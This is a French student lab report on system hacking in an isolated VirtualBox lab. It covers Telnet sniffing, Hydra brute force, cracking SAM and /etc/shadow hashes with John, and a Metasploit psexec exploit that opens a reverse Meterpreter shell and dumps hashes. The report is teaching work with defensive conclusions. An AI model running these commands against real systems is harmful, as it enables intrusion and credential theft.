# Pentesting - TP3 System Hacking

**Institut Supérieur d'Informatique - IPST Tunis - Mastère SSII, Semestre 3**

**Enseignante :** Dr. Nihel BEN YOUSSEF

**Réalisé par :** Talel CHAANBI et Mahdi GATTOUSSI

**Année universitaire :** 2026 - 2027

> **Note sur la réalisation :** toutes les manipulations ont été effectuées dans des machines virtuelles personnelles (VirtualBox), sur un réseau NAT isolé `10.0.3.0/24`, à des fins strictement pédagogiques. Les captures d'écran insérées dans ce document correspondent à l'exécution réelle de chaque activité.

## 1. Introduction

Le *System Hacking* regroupe les techniques utilisées par un attaquant, une fois la phase de reconnaissance terminée, pour obtenir un accès à un système, élever ses privilèges, puis dissimuler sa présence ou des données. Dans un cadre de pentesting, l'objectif est de comprendre ces techniques offensives afin de mieux protéger les systèmes.

Ce TP met en œuvre trois familles de techniques : l'obtention d'accès (*Gaining Access*) par attaques en ligne et hors ligne sur des mots de passe, l'exploitation d'une vulnérabilité avec Metasploit, et la dissimulation de données par stéganographie. Toutes les manipulations sont réalisées dans des machines virtuelles personnelles, à des fins strictement pédagogiques.

**Avertissement :** les outils présentés (Hydra, pwdump, Ophcrack, John the Ripper, Metasploit, etc.) ne sont utilisés que sur nos propres machines, dans un cadre académique. Leur utilisation sur une cible sans autorisation est illégale.

## 2. Environnement de travail

Le laboratoire repose sur deux machines virtuelles connectées sur un même réseau NAT privé (`10.0.3.0/24`, passerelle `10.0.3.1`). Pour simplifier le lab, le rôle de serveur Telnet et de cible Linux hors ligne est tenu par la machine Kali elle-même (aucune VM Ubuntu séparée n'a été nécessaire).

| Machine | Rôle | Adresse IP | Identifiants de test |
|---|---|---|---|
| Kali Linux 2026.3 | Machine d'attaque (Hydra, John, Metasploit) **et** serveur Telnet/SSH + cible Linux hors ligne | `10.0.3.3` | `kali` / `kali` - compte cible : `tp3user` / `ab12` - cible John : `victime` / `123456` |
| Windows 7 SP1 (image d'évaluation IE11) | Cible Windows : hash SAM, Metasploit, OpenStego | `10.0.3.4` | `IEUser` / `Passw0rd!` - compte cible : `victime` / `pass` |

Les deux VM communiquent sur le réseau `tp3net` (10.0.3.0/24).

**Configuration réseau relevée - Kali (`ip a`) :**

![Configuration réseau Kali : interface eth0 en 10.0.3.3](captures/capture_1a_reseau_kali.png)

**Configuration réseau relevée - Windows 7 (`ipconfig`) :**

![Configuration réseau Windows 7 : 10.0.3.4, machine IEWIN7](captures/capture_1b_reseau_win7.png)

## 3. Partie 1 - Gaining Access

Cette partie vise à obtenir un mot de passe par différentes méthodes : interception du trafic, attaque en ligne par dictionnaire, puis attaques hors ligne sur les empreintes (hash) stockées.

### 3.1 Connexion client/serveur Telnet

**Objectif :** établir une connexion Telnet entre le client et le serveur, avec un login et un mot de passe de 4 caractères maximum, puis créer un dossier à distance.

```
# --- Côté serveur : installer et démarrer le service Telnet ---
sudo apt update && sudo apt install telnetd inetutils-inetd -y
sudo systemctl enable --now inetutils-inetd
sudo adduser tp3user            # mot de passe de 4 caractères : ab12

# --- Côté client : se connecter et créer un dossier ---
telnet 10.0.3.3
# login: tp3user
# Password: ****
mkdir dossier_tp3 && ls
```

**Observations :** la connexion aboutit après saisie du login et du mot de passe ; l'invite distante `tp3user@kali:~$` s'affiche. La commande `mkdir` crée le dossier `dossier_tp3`, confirmé par `ls`. Le client a donc pris la main sur le serveur à distance via Telnet.

![Connexion Telnet réussie : login tp3user et création du dossier distant dossier_tp3](captures/capture_2_telnet.png)

### 3.2 Attaque passive en ligne - écoute du trafic (Wireshark / tshark)

**Objectif :** capturer le trafic Telnet et en extraire le mot de passe, pour montrer que Telnet transmet les identifiants en clair.

```
# 1. Lancer la capture sur l'interface du réseau virtuel AVANT la connexion
sudo tshark -i eth0 -f "tcp port 23" -w telnet.pcap
# (équivalent graphique : Wireshark, filtre d'affichage "telnet",
#  puis clic droit sur un paquet > Follow > TCP Stream)
# 2. Refaire la connexion Telnet (3.1) pendant la capture
# 3. Reconstituer le flux : on lit le login et le mot de passe en clair
```

**Observations :** en suivant le flux TCP, on lit en clair l'enchaînement de la connexion : le serveur envoie l'invite `login:` puis `Password:`, et le client transmet le login `tp3user` puis le mot de passe `ab12`, caractère par caractère. Le mot de passe apparaît donc en clair, sans aucun chiffrement. Cela prouve que Telnet est un protocole non sécurisé : un simple écouteur sur le réseau récupère les identifiants. C'est pourquoi **SSH** doit lui être préféré.

![Trafic Telnet capturé : le login tp3user et le mot de passe ab12 apparaissent en clair](captures/capture_3_wireshark.png)

### 3.3 Attaque active en ligne - Hydra

**Objectif :** avec Hydra sur Kali, créer un dictionnaire personnel et réaliser une attaque par dictionnaire pour retrouver le mot de passe du compte `tp3user`.

```
# Créer le dictionnaire (un mot de passe candidat par ligne, en incluant le bon)
nano dico.txt            # 1234, admin, password, root, toor, abcd, ab12, 0000, qwerty, test

# Attaque par dictionnaire
hydra -l tp3user -P dico.txt -t 4 -f ssh://10.0.3.3
```

**Observations :** Hydra teste successivement chaque mot du dictionnaire comme mot de passe pour le login `tp3user`. Lorsqu'il tombe sur le bon, il affiche la ligne `[22][ssh] host: 10.0.3.3   login: tp3user   password: ab12` et signale « 1 valid password found ». Le mot de passe est retrouvé en quelques secondes car il figurait dans le dictionnaire : cela illustre le danger des mots de passe faibles et l'intérêt de limiter le nombre de tentatives (protection anti-brute force).

> **Note d'adaptation :** la connexion est démontrée sur **Telnet** aux activités 3.1 et 3.2 (identifiants en clair). Pour l'attaque par dictionnaire, le module Telnet de Hydra s'est révélé peu fiable (Hydra signale lui-même « *telnet is by its nature unreliable to analyze* »). L'attaque a donc été menée sur le **même compte `tp3user`** via **SSH**, module robuste de Hydra ; le principe (brute-force en ligne par dictionnaire) et le résultat sont identiques.

![Hydra retrouve le mot de passe : login tp3user / password ab12](captures/capture_4_hydra.png)

### 3.4 Attaque hors ligne - Windows (empreintes SAM NTLM)

**Objectif :** extraire les empreintes du fichier SAM d'une VM Windows, puis casser le mot de passe d'un nouvel utilisateur à mot de passe court.

```
# Sur Windows 7 (invite en administrateur) : créer l'utilisateur cible
net user victime pass /add        # mot de passe de 4 caractères

# Extraire les empreintes du fichier SAM
#   - méthode "classique" : pwdump7.exe > hashes.txt
#   - méthode utilisée ici : hashdump via la session Meterpreter (cf. 4.2)
# Casser l'empreinte NTLM depuis Kali :
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hashes_win.txt
john --format=NT --show hashes_win.txt
```

**Observations :** les mots de passe Windows sont stockés sous forme d'empreintes NTLM dans le fichier SAM. La ligne extraite a la forme `utilisateur:RID:hashLM:hashNTLM:::` (le hash LM `aad3b435b51404ee…` indique que LM est désactivé, seul le NTLM est réellement stocké). Le mot de passe du nouvel utilisateur `victime` (`pass`) est retrouvé quasi instantanément car il est court et figure dans le dictionnaire `rockyou`. Cela montre qu'un mot de passe court est vulnérable, et qu'il faut des mots de passe longs ainsi que le chiffrement du disque.

> **Note d'adaptation :** l'énoncé prévoit **Ophcrack** avec la rainbow table *Vista free*. Les empreintes NTLM ayant été obtenues (via `hashdump`), le cassage a été réalisé directement avec **John the Ripper** en mode NTLM (`--format=NT`), qui donne exactement le même résultat (`victime : pass`) sans télécharger de table arc-en-ciel de ~500 Mo. Le principe - attaque **hors ligne** sur l'empreinte NTLM du SAM - est identique à celui d'Ophcrack.

![Empreintes SAM NTLM et cassage du mot de passe Windows victime:pass avec John](captures/capture_5_windows_hash.png)

### 3.5 Attaque hors ligne - Linux (John the Ripper)

**Objectif :** créer un utilisateur Linux avec un mot de passe simple, puis casser son mot de passe stocké dans `/etc/shadow` avec John the Ripper.

```
# Créer l'utilisateur
sudo useradd -m victime ; echo "victime:123456" | sudo chpasswd

# Fusionner /etc/passwd et /etc/shadow en un fichier exploitable par John
sudo unshadow /etc/passwd /etc/shadow > mdp.txt

# Casser le mot de passe puis l'afficher
john --format=crypt --wordlist=/usr/share/wordlists/rockyou.txt mdp.txt
john --format=crypt --show mdp.txt
```

**Observations :** `unshadow` fusionne `/etc/passwd` et `/etc/shadow` en un seul fichier. John essaie alors de nombreuses combinaisons (dictionnaire `rockyou`) et retrouve le mot de passe `123456`, affiché avec `john --show`. Le temps de cassage dépend directement de la complexité du mot de passe : trivial pour un mot simple, très long pour un mot de passe aléatoire. Sous Linux, les empreintes modernes sont au format **yescrypt** (`$y$…`) ; l'option `--format=crypt` permet à John de les traiter.

![John the Ripper casse le mot de passe Linux : victime : 123456](captures/capture_6_john_linux.png)

## 4. Partie 2 - Exploitation de vulnérabilités / Escalade de privilèges

Metasploit Framework (présent dans Kali) est une plateforme open source permettant de développer et d'exécuter des exploits afin d'exploiter une vulnérabilité d'un système cible. Il s'utilise en ligne de commande (`msfconsole`) ou via l'interface graphique Armitage.

### 4.1 Étude des vulnérabilités et des exploits

Une vulnérabilité est une faille d'un système (erreur de programmation, mauvaise configuration, service non mis à jour) qui peut être utilisée pour en prendre le contrôle. Metasploit permet d'exploiter plusieurs familles de vulnérabilités, notamment :

- **Débordement de tampon (buffer overflow)** : l'écriture au-delà d'une zone mémoire permet d'injecter et d'exécuter du code.
- **Exécution de code à distance (RCE)** : une faille d'un service réseau permet de lancer des commandes sur la cible (ex. EternalBlue sur le service SMB).
- **Mauvaise configuration / identifiants par défaut** : services inutiles exposés, comptes faibles (ex. module `psexec` via un compte administrateur).

Trois notions sont essentielles dans Metasploit :

- **Exploit** : le code qui exploite une vulnérabilité précise.
- **Payload** : le code exécuté sur la cible une fois la faille exploitée (ex. ouvrir un shell).
- **Meterpreter** : un payload avancé qui fournit un shell distant complet, résidant en mémoire (`sysinfo`, `getuid`, `hashdump`, capture d'écran, etc.).

Le déroulé type consiste à chercher un exploit (`search`), le sélectionner (`use`), configurer ses options (`show options`, `set`), puis le lancer (`exploit`).

### 4.2 Exploitation d'une faille sur la VM Windows

**Objectif :** obtenir une session Meterpreter avec les privilèges les plus élevés (SYSTEM) sur la VM Windows victime avec `msfconsole`, en expliquant chaque étape.

**Vérification préalable - EternalBlue (MS17-010) :** le module de détection a été exécuté contre la cible :

```
msfconsole
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 10.0.3.4
run        # résultat : "Host does NOT appear vulnerable"
```

L'image d'évaluation de Windows 7 utilisée est **déjà corrigée contre MS17-010** : EternalBlue n'est donc pas exploitable sur cette cible (ce qui illustre, de façon concrète, l'efficacité de l'application des correctifs de sécurité).

**Faille réellement exploitée :** exécution de code à distance **authentifiée** via le module `exploit/windows/smb/psexec`, en s'appuyant sur le compte administrateur local de la machine (service SMB exposé + compte à mot de passe connu/faible). Ce module crée un service temporaire sur la cible qui exécute le payload Meterpreter.

```
msfconsole
use exploit/windows/smb/psexec
set RHOSTS 10.0.3.4                              # la cible Windows
set SMBUser IEUser                               # compte administrateur local
set SMBPass Passw0rd!
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.3.3                               # la machine attaquante (Kali)
set LPORT 4444
exploit

# Une fois la session Meterpreter ouverte :
getuid        # privilèges obtenus : NT AUTHORITY\SYSTEM
sysinfo       # informations sur la cible (IEWIN7, Windows 7 SP1)
hashdump      # extraction des empreintes NTLM du SAM (réutilisées en 3.4)
```

**Explication et résultat :** `use` charge le module ; `show options` liste les paramètres à renseigner. On définit `RHOSTS` (l'adresse de la VM Windows), les identifiants SMB, et pour un payload `reverse_tcp`, `LHOST` (l'adresse de Kali) vers laquelle la cible rouvre une connexion - ce qui permet de traverser les pare-feu sortants. La commande `exploit` déclenche l'attaque : une session Meterpreter s'ouvre. `getuid` montre alors que l'on dispose des privilèges les plus élevés - **NT AUTHORITY\SYSTEM** - ce qui constitue l'escalade de privilèges recherchée ; `sysinfo` confirme la cible (IEWIN7, Windows 7 Build 7601 SP1) et `hashdump` extrait les empreintes NTLM exploitées à l'activité 3.4.

![Session Meterpreter obtenue : getuid = NT AUTHORITY\SYSTEM et sysinfo de la cible IEWIN7](captures/capture_7_meterpreter.png)

## 5. Partie 3 - Dissimulation de fichiers (stéganographie)

La stéganographie est l'art de la dissimulation : faire passer inaperçu un message à l'intérieur d'un autre support (image, son, vidéo). OpenStego est une application open source légère permettant de cacher un contenu confidentiel dans une image.

### 5.1 Cacher et extraire un message avec OpenStego

**Objectif :** sur la machine Windows, utiliser OpenStego pour cacher un texte secret dans une image, puis l'extraire.

**Préparation :** une image de couverture `cover.png` et un fichier texte secret `secret.txt` (contenant un message et un *flag*). Le chiffrement du message est activé (AES-128) avec un mot de passe.

**a) Dissimulation (onglet « Hide data »)**

On renseigne le fichier message (`secret.txt`), l'image de couverture (`cover.png`), l'image de sortie (`image_porteuse.png`) et un mot de passe (algorithme AES-128), puis on clique sur **Hide data**.

![OpenStego Hide data : champs renseignés](captures/stego_1_hide_config.jpg)

OpenStego confirme l'opération par le message « *Message embedded into 1 cover file(s). Skipped 0 file(s)* » : l'image porteuse `image_porteuse.png` est créée.

![OpenStego : confirmation de la dissimulation](captures/stego_2_hide_success.jpg)

**b) Extraction (onglet « Extract data »)**

On fournit l'image porteuse (`image_porteuse.png`), un dossier de sortie et le mot de passe, puis on clique sur **Extract data**.

![OpenStego : extraction réussie du message](captures/stego_3_extract_success.jpg)

**Observations :** après l'opération « Hide data », l'image porteuse est visuellement identique à l'image d'origine : rien ne laisse deviner qu'elle contient un message. L'opération « Extract data » restitue un fichier `secret.txt` **strictement identique** à l'original (vérifié par comparaison des deux fichiers) ; avec un mauvais mot de passe, l'extraction échoue, car le message est chiffré en AES-128. La stéganographie cache donc l'existence même du message (contrairement à la cryptographie, qui le rend seulement illisible), et son couplage avec le chiffrement en fait une technique discrète d'exfiltration de données.

## 6. Conclusion

Ce TP a mis en œuvre les trois grandes phases du System Hacking : l'obtention d'accès, l'escalade de privilèges et la dissimulation de données. Les enseignements de sécurité à retenir :

- **Telnet** transmet les identifiants en clair → le remplacer par **SSH**.
- **Mots de passe faibles** cassés en quelques secondes (Hydra, John, Ophcrack) → imposer des mots de passe longs et complexes, limiter les tentatives.
- **Empreintes locales** : le fichier SAM et `/etc/shadow` sont des cibles → chiffrement du disque, privilèges restreints.
- **Vulnérabilités** (EternalBlue) → **appliquer les correctifs** : la cible Windows, étant à jour pour MS17-010, n'était pas exploitable par EternalBlue, ce qui démontre concrètement l'efficacité des mises à jour ; désactiver les services inutiles (SMB, comptes exposés).
- **Stéganographie** : technique d'exfiltration discrète → surveiller les fichiers sortants.

**Conclusion personnelle :** Ce TP nous a permis de passer de la théorie à la pratique : voir de nos propres yeux un mot de passe Telnet s'afficher en clair dans Wireshark, ou obtenir un shell SYSTEM sur Windows avec Metasploit, rend beaucoup plus concrète la raison d'être des bonnes pratiques de sécurité (SSH à la place de Telnet, mots de passe longs, application des correctifs). La principale difficulté a été la mise en place et la fiabilisation de l'environnement de laboratoire - configuration du réseau entre les deux machines virtuelles, services à activer côté cible, et comportement parfois instable de certains outils (le module Telnet de Hydra, par exemple) qu'il a fallu contourner tout en gardant la même démonstration. Nous retenons surtout qu'un système n'est sûr que si chaque maillon l'est : un seul service mal configuré ou un seul mot de passe faible suffit à compromettre toute la machine.
